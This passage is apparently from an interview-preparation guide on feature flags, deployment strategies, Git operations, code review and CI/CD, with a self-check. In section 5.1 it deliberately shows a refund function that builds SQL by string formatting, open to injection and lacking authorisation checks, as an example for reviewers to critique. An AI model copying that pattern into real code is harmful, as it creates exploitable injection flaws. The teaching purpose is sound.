def is_enabled(flag: str, user_id: str, percent: int) -> bool:
    return bucket(flag, user_id) < percent


users = [f"user-{n}" for n in range(10_000)]
at_1 = {u for u in users if is_enabled("new-checkout", u, 1)}
at_10 = {u for u in users if is_enabled("new-checkout", u, 10)}
other = {u for u in users if is_enabled("new-search", u, 10)}
print(len(at_1), len(at_10), at_1 <= at_10)
print("in both 10% groups:", len(at_10 & other))
```

Real output:

```text
109 1009 True
in both 10% groups: 101
```

A hash gives the same result for the same input, so each user stays in one group. The groups have about the right size. `at_1 <= at_10` is true: when you go from 1 % to 10 %, nobody who had the feature loses it. The flag name is part of the input. Otherwise the same unlucky users would test every experiment. Here only 101 users, about 10 % of 10 %, are in both.

The percentage itself lives in a database table, in AWS AppConfig, or in a service such as LaunchDarkly or the open-source Unleash. The application caches it for some seconds. Decide what happens when the flag service is down: usually the old path.

**The price is flag debt.** Each flag doubles the number of possible combinations: 10 flags give 2¹⁰ = 1,024, and nobody tests them all. A flag that is on for everybody since last year is an `if` with a dead branch. So give each flag an owner and an end date, and remove it when the release is finished. Permanent flags are fine for two purposes: a *kill switch* for an expensive feature, and permissions per customer.

### 3.8 The section in one minute

> 🎯 **The answer:** "The choice depends on what a failure costs and how fast you can detect it.
>
> **Blue/green** gives instant rollback, which is what you want when a bad deploy is expensive — payments, checkout. The cost is double infrastructure during the cutover, and the hard part is the database, because both versions have to work against the same schema.
>
> **Canary** is my preference where the system is well-instrumented, because it limits blast radius to a small percentage of users and you catch problems with real traffic rather than synthetic tests. It only works if you have enough traffic, and metrics good enough to make the go/no-go call automatically.
>
> **Feature flags** are what I'd combine with either, because they decouple *deploy* from *release*. You ship the code dark, then turn it on for internal users, then 1%, then everyone — and turning it off doesn't require a deployment. The discipline you need is removing flags once they're permanent, or you accumulate untested code paths.
>
> The constraint underneath all of them is **backward compatibility.** Rolling and canary mean two versions run at once, so the new code must work with the old schema and the old code must tolerate the new one. That's the **expand–contract** pattern: add the new column, dual-write, backfill, switch reads, stop writing the old, drop it. Six steps instead of one, but no downtime, and until the old column stops being written, every step is reversible."

**That last paragraph connects directly to Day 6's zero-downtime migrations.** Making that connection unprompted is a senior signal.

---

## 4. Git — the 2/4 that shouldn't be

Your checklist item was **Merge VS Rebase**, and the interviewer noted you have professional experience with merge/rebase/squash trade-offs and feature branches. So the score is likely about depth. This section shows the three operations on one small repository, so that you can explain them from the picture.

### 4.1 The starting point

Three facts first. A **commit** is a snapshot of all files plus a pointer to its *parent*, the commit before it. Its name is a hash calculated from its content **and its parent**. A **branch** is a movable name for one commit.

`feature` was created from commit B. Meanwhile a colleague added C to `main`. `git log --graph --oneline --all` draws it, newest first:

```text
* 88e0340 F2: add refund tests          ← feature
* 9a34f0b F1: add refund endpoint
| * e40bdf0 C: colleague's change       ← main
|/
* a4916d6 B: base work
* a3845f7 A: initial
```

How does the feature get into `main`?

### 4.2 Merge: join the two lines

`git switch main && git merge --no-ff feature`:

```text
*   a28bb72 Merge feature
|\
| * 88e0340 F2: add refund tests
| * 9a34f0b F1: add refund endpoint
* | e40bdf0 C: colleague's change
|/
* a4916d6 B: base work
```

Git compares both ends with their common ancestor B, combines the changes, and creates a **merge commit** with two parents. All old commits keep their hashes. The history shows what really happened.

If `main` had not moved, Git would only move the name `main` forward to F2. That is a **fast-forward**; `--no-ff` asks for a merge commit in any case.

### 4.3 Rebase: replay the commits on a new base

`git switch feature && git rebase main`:

```text
* 8650f2e F2: add refund tests          ← new hash (was 88e0340)
* 8910709 F1: add refund endpoint       ← new hash (was 9a34f0b)
* e40bdf0 C: colleague's change
* a4916d6 B: base work
```

Git takes the change of F1, applies it on top of C and makes a new commit. Then the same for F2. The history is a straight line, which is easy to read. But F1 has a new parent, so it has a **new hash**. These are copies, and the originals are abandoned.

Now you understand conflicts. Merge compares the two ends once, so you resolve a conflict once. Rebase applies commits one by one, so you may have to resolve the same area several times.

### 4.4 The golden rule, demonstrated

**Never rebase a branch that others have pulled.** Suppose Bob pulled `feat` with F1 and added a commit. You rebase `feat` on `main` and force-push. Bob runs `git pull`. Git first refuses (`Need to specify how to reconcile divergent branches`), because both sides have commits that the other lacks. Bob chooses the merge, `git pull --no-rebase`, and gets:

```text
*   c4837ec Merge branch 'feat'
|\
| * 19de1ef F1                     ← your copy
| * 5b7c991 C
* | a7a0bb5 Bob: builds on F1
* | 2dc353b F1                     ← the original, still on Bob's machine
|/
* 3872b9d base
```

F1 exists twice. If Bob pushes this, everybody has it. Nothing is lost, but the history is confusing and conflicts appear in places that nobody touched.

On your own branch, a rebase is fine. You then have to push with force, because the server has the old commits. Use `git push --force-with-lease`. It refuses if the server has commits that you haven't seen; plain `--force` would delete them.

### 4.5 Squash: one commit per pull request

`git merge --squash feature && git commit -m "Add refunds (#42)"`, or the button "Squash and merge" on GitHub:

```text
* d64fc95 Add refunds (#42)
* e40bdf0 C: colleague's change
* a4916d6 B: base work
```

All changes of the branch become one new commit. Your ten commits named "fix" and "fix again" disappear from `main`. One pull request is one commit, so you undo a feature with one `git revert`. The cost is the lost detail, which hurts if the pull request was large.

| | Merge | Rebase | Squash |
|---|---|---|---|
| **History** | Preserves the true topology, adds a merge commit | Linear, rewritten | Linear, one commit per PR |
| **Commit hashes** | Unchanged | **Rewritten** | One new commit |
| **Conflicts** | Resolved once | Potentially once per replayed commit | Resolved once |
| **Safe on shared branches?** | ✅ | ❌ **Never rebase a branch others have pulled** | ✅ for `main`; delete the feature branch afterwards |

> **The policy answer:** "Rebase locally to keep my feature branch current and tidy before opening a PR. Merge or squash into main. The rule is the golden rule of rebasing — never rewrite history that someone else has based work on, because their next pull creates duplicate commits and a mess."

### 4.6 `git bisect`: find the guilty commit

**The problem.** A fee of 1.5 % on 11.00 francs was 17 cents, and now it is 16. It was right 99 commits ago. Reading them all takes a day.

`git bisect` does a binary search. You name one bad commit and one good one. Git checks out the middle, you say good or bad, and half of the candidates are gone. With a test script it runs alone. The script must exit with 0 for good and 1 for bad:

```python
# check.py, kept OUTSIDE the repository, so that checking out old commits doesn't change it
import sys

sys.path.insert(0, ".")
from fees import fee

sys.exit(0 if fee(1100) == 17 else 1)
```

```bash
git bisect start HEAD HEAD~99        # first the bad commit, then the good one
git bisect run python3 ../check.py
git bisect reset                     # go back to where you were
```

Real output, shortened:

```text
Bisecting: 49 revisions left to test after this (roughly 6 steps)
[547b9d6…] change 50
Bisecting: 24 revisions left to test after this (roughly 5 steps)
[bd4c709…] change 75
…
4fa37f91b0ca0cdaf109529c7314504e830080c4 is the first bad commit
    change 63
```

Seven tests instead of 99, because log₂ 99 ≈ 6.6. For 1,000 commits it needs about ten. It works best when each commit on `main` passes the tests, which is one more reason for CI. If a commit can't be tested, the script exits with 125 and Git skips it.

### 4.7 `git reflog`: get "lost" commits back

You run `git reset --hard HEAD~2` on the wrong branch, and two commits disappear from the log. They still exist. Git writes down every position of `HEAD` (the commit you are on) in the **reflog**:

```text
$ git reflog
e40bdf0 HEAD@{0}: reset: moving to HEAD~2
8650f2e HEAD@{1}: checkout: moving from main to feature
```

Line 1 is the mistake; line 2 is where you were before. `git reset --hard 'HEAD@{1}'` brings both commits back. This also repairs a bad rebase or a deleted branch (`git branch feature 8650f2e`). Two limits: the reflog exists only on your machine and keeps entries for 30 to 90 days by default, and it can't restore changes that were never committed.

### 4.8 The other commands worth knowing cold

| Command | What it does | When |
|---|---|---|
| `git rebase -i HEAD~5` | Opens a list of the last 5 commits; change `pick` to `squash`, `reword` or `drop` | Tidy your branch before review |
| `git cherry-pick <sha>` | Copies one commit onto the current branch | Bring a hotfix from `main` to a release branch |
| `git revert <sha>` | Adds a **new** commit with the opposite change | Undo something on `main`; safe on shared branches |
| `git reset <sha>` | Moves the branch name back; `--hard` also overwrites your files | Only for commits that you haven't pushed |
| `git stash` / `git stash pop` | Puts uncommitted changes aside / brings them back | Short interruption |
| `git worktree add ../hotfix main` | A second folder of the same repository on another branch | Hotfix without touching your current work |

`revert` or `reset`? If anybody else can have the commit, use `revert`. Git's internals (objects, refs, how rebase rewrites) are in `tooling/12_git_github_actions.md` §1.

### 4.9 Branching models

A branching model is a team's agreement about which branches exist and how long they live.

```text
TRUNK-BASED   main ──●──●──●──●──●──▶  deploy from here, several times a day
                      \_/   \_/        branches live for hours, 1–2 days at most

GITFLOW       main    ──●───────────────●──▶   released versions only
              release    \        ●──●─/       stabilise version 2.4
              develop ●──●──●──●──/──●──▶      integration
              feature     \_●_●_/              branches live for weeks
              (plus hotfix branches from main)
```

- **Trunk-based** — short-lived branches, merge to main daily, feature flags for incomplete work. **The best fit for CI/CD,** because it *is* continuous integration.
- **GitHub Flow** — `main` plus feature branches plus a pull request; deploy after the merge. In practice it is trunk-based if the branches are short.
- **GitFlow** — develop, release, hotfix and feature branches. Heavy. It suits products with several versions in the field at the same time, such as software installed at the customer or in a device. A web service has only one version in production, so for it the extra branches only delay integration. **Widely considered overkill for web services now** — saying so shows judgement.

### 4.10 The section in one minute

Merge joins two lines and keeps all commits. Rebase copies commits onto a new base, so they get new hashes. Squash makes one commit out of a pull request. Rebase your own branch, merge or squash into `main`, never rebase what others have pulled. `bisect` finds the commit that introduced a bug in log₂ n steps, `reflog` recovers "lost" commits, `revert` undoes on shared branches. Trunk-based development with feature flags fits CI/CD; GitFlow fits software with several supported versions.

---

## 5. Code review and standards

### 5.1 What a review is for

A review catches errors, but its second effect is as valuable: at least two people know each part of the code, and the team converges on one way of doing things.

**What you look for, in priority order:** correctness → security → **is it tested?** → design and maintainability → performance where it matters → style (which should be automated away entirely).

The order matters because attention is limited. Take this change:

```python
def refund(payment_id: str, amount: float) -> None:
    payment = db.get(payment_id)
    db.execute(f"UPDATE payments SET refunded = {amount} WHERE id = '{payment_id}'")
    gateway.refund(payment.reference, amount)
```

A weak review says "please rename the variable". A good review goes down the list:

1. **Correctness.** Two refunds of 60 on a payment of 100: nothing checks the sum. `float` is wrong for money. If the gateway call fails, the database already says "refunded".
2. **Security.** The SQL is built from strings, so injection is possible. Nobody checks whether this user may refund this payment.
3. **Tests.** Where is the test for the second refund, and for the gateway timeout?
4. **Design.** Should this have an idempotency key, so that a retry doesn't refund twice?

### 5.2 How to write comments that help

- Explain the reason and offer a way out: "If the gateway times out here, the row says *refunded* but no money moved. Could we save the state `pending` first?" Not: "This is wrong."
- Mark the weight. Many teams use prefixes: `blocking:`, `suggestion:`, `question:`, `nit:` (from nitpicking, a detail that may be ignored).
- Comment on the code, never on the person.
- Answer within some hours. A pull request that waits for two days produces long-lived branches, and so destroys CI.

As the author, keep it small, describe *why* and how you tested, and read your own diff before you ask others.

> "Style should never be a review comment. If `ruff format` and `ruff check` run in CI, no human wastes attention on formatting, and the review is about design and correctness. I want reviews to be small — a 400-line PR gets a rubber stamp, a 50-line PR gets real scrutiny. And I try to distinguish blocking comments from suggestions explicitly, because ambiguity there is what makes reviews feel adversarial."

### 5.3 Standards that a machine enforces

- **`ruff`**: linter and formatter in one program; it replaces black, isort and flake8.
- **`mypy` or `pyright`**: check the type annotations without running the code.
- **`pre-commit`**: a tool that runs such checks automatically at each `git commit`. It gives you the answer in two seconds instead of two minutes. It can be skipped with `--no-verify`, so the same checks must also run in CI.
- **Branch protection**: a GitHub setting for `main`. Nobody pushes directly, the CI jobs must be green, and at least one person must approve.
- **Conventional Commits**: an agreement for commit messages, such as `feat: add partial refunds`, `fix: round fees half up`, `feat!: remove v1 API`. A program can then calculate the next version and write the list of changes. **Semantic versioning** numbers versions MAJOR.MINOR.PATCH: `fix` raises PATCH (2.4.1 → 2.4.2), `feat` raises MINOR (→ 2.5.0), and a breaking change, marked `!`, raises MAJOR (→ 3.0.0). This is useful for libraries. A web service is usually identified by its commit SHA.

---

## 6. Self-check

1. CI vs Continuous Delivery vs Continuous Deployment.
2. Why is CI a practice rather than a tool?
3. Why tag images by SHA rather than `latest`?
4. Why must the same artifact promote across environments?
5. Blue/green vs canary — when each, and what does each cost?
6. What do feature flags decouple, and what's their downside?
7. Why does rolling deployment require backward compatibility, and what pattern delivers it?
8. Merge vs rebase vs squash — and the golden rule of rebasing.
9. What is `git bisect` for? What is `git reflog` for?
10. Trunk-based vs GitFlow — when is GitFlow justified?
11. What should never appear in a code review comment, and why?
12. How does a GitHub Actions job deploy to AWS without any stored access key?
13. What do `concurrency`, `matrix` and `environment` do in a workflow?
14. Name the five DORA metrics. What is the main research result?
15. When do database migrations run in a deployment, and why not in each instance at startup?
16. A release is broken in production. Roll back or roll forward?
17. Why pin third-party actions to a commit SHA?

<details markdown="1">
<summary><strong>Answers</strong></summary>

**1.** CI: everybody merges small changes to trunk often, and each one is built and tested. Delivery: every change that passes can be deployed at any time, and a person decides. Deployment: every change that passes goes to production automatically.

**2.** The benefit comes from integrating small changes daily and repairing a broken trunk at once. A CI server that tests three-week-old branches finds integration problems as late as before.

**3.** `latest` is a movable name. You can't tell which code is running, you can't name the previous version for a rollback, and a restarted machine may pull something newer. A SHA tag names one commit.

**4.** Two builds of the same commit can differ, for example because the base image was updated. Only the image that was tested in staging has been tested. Configuration differs per environment, the image doesn't.

**5.** Blue/green when a bad version is expensive and you need a way back in seconds; it costs double capacity during the release. Canary when you have enough traffic and good metrics, to hurt only a few percent of the customers; it costs instrumentation and time. In both cases old and new share one database.

**6.** Deploying code from releasing a feature. The downside is flag debt: old flags leave dead branches and untested combinations, so each flag needs an owner and an end date.

**7.** Old and new instances serve traffic at the same time against one database. Expand–contract: add the new structure, write both, backfill, switch reads, stop writing the old one, drop it.

**8.** Merge adds a commit with two parents and keeps the hashes. Rebase replays commits on a new base and gives them new hashes. Squash turns a branch into one commit. Golden rule: never rebase commits that others have pulled, because they end up with both the originals and the copies.

**9.** `bisect` finds the commit that introduced a bug by binary search, alone if you give it a script. `reflog` lists the previous positions of `HEAD` on your machine, so you can recover commits after a bad reset, a rebase or a deleted branch.

**10.** GitFlow is justified when several released versions must be supported at the same time, such as installed software or device firmware. For a web service with one version in production, trunk-based is simpler and integrates earlier.

**11.** Style. A formatter and a linter in CI decide it, so people spend their attention on correctness, security and design.

**12.** With OIDC. The job has `id-token: write` and gets a short-lived token signed by GitHub, with the repository and environment in the `sub` claim. AWS trusts GitHub as identity provider, and the role's trust policy accepts only that `sub`. STS returns temporary credentials.

**13.** `concurrency` allows one active run per group and can cancel the older one; use that for pull requests, not for deployments. `matrix` runs one copy of a job per value, in parallel. `environment` adds approval rules, separate secrets and a deployment history.

**14.** Change lead time, deployment frequency, failed deployment recovery time, change fail rate, deployment rework rate. Speed and stability go together; small changes improve both.

**15.** Expanding migrations run once, in their own step, before the new code starts. In each instance at startup, several would run at the same time, and a failure would stop instances in the middle of the rollout. Contracting migrations run in a later release, when no running version uses the old structure.

**16.** Roll back first if the old version still works with the current data: it is known to be good and needs no new code. Or switch off the feature flag. Roll forward if going back is impossible, for example after a column was dropped.

**17.** A tag can be moved to other code, and that code runs with your pipeline's token and secrets. In March 2026 this happened to almost all tags of `trivy-action`. A full commit SHA always means the same code.

</details>

**Tomorrow: Unix — never tested, L2 checklist 0 of 2. Likely to appear next round.**
